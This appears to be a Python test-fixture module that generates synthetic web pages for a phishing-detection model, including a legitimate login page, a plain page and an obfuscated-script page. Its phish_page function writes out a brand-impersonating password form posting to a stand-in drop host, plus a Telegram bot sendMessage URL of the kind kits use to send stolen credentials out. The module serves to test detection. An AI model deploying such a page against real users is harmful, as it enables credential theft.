"""Small synthetic pages for URL model tests.

These are written by hand to show the signals the features look for. None is a
real phishing kit, and none works: the forms post to example hosts.
"""

from __future__ import annotations

import base64


def phish_page(brand: str) -> str:
    """A password form posting to another host, the brand in the title, and a
    Telegram bot address in a script, as kits use to send stolen passwords."""
    name = brand.capitalize()
    return f"""<!doctype html>
<html><head><title>Sign in to your {name} account</title>
<link rel="icon" href="https://www.{brand}.com/favicon.ico"></head>
<body>
<h1>{name}</h1>
<p>Your account has been limited. Verify your identity to continue.</p>
<form method="post" action="https://collect.example-drop.top/next.php">
  <label>Email</label><input type="email" name="email">
  <label>Password</label><input type="password" name="pass">
  <input type="hidden" name="step" value="1">
  <button>Log in</button>
</form>
<a href="#">Forgot password?</a> <a href="javascript:void(0)">Help</a>
<script>
var u = "https://api.telegram.org/bot123456:ABC/sendMessage";
</script>
</body></html>"""


def login_page(brand: str) -> str:
    """A real-looking sign-in page posting to its own site."""
    name = brand.capitalize()
    return f"""<!doctype html>
<html><head><title>Log in to your {name} account</title>
<link rel="icon" href="/favicon.ico"></head>
<body>
<form method="post" action="/signin">
  <label>Email or mobile number</label><input type="email" name="login_email">
  <label>Password</label><input type="password" name="login_password">
  <button>Log In</button>
</form>
<a href="/help">Help</a> <a href="/privacy">Privacy</a> <a href="/legal">Legal</a>
<script src="/static/app.js"></script>
</body></html>"""


def plain_page() -> str:
    return """<!doctype html>
<html><head><title>Garden notes</title></head>
<body><h1>Tomatoes in December</h1>
<p>Keep them warm and water them less.</p>
<a href="/notes/2">Next</a> <a href="https://en.wikipedia.org/wiki/Tomato">Tomato</a>
</body></html>"""


def obfuscated_page() -> str:
    blob = base64.b64encode(bytes(range(256)) * 6).decode()  # about 2 KB
    return f"""<html><head><title>Loading</title></head><body>
<script>var d = "{blob}"; eval(atob(d)); unescape("%41");
String.fromCharCode(72, 105);</script></body></html>"""


def unique_text(n: int) -> str:
    """Visible text unique to `n`. Page hashes ignore numbers, comments and
    attribute values, so test pages must differ in their words."""
    return "<p>" + "".join(chr(97 + int(d)) for d in str(n)) + "</p>"
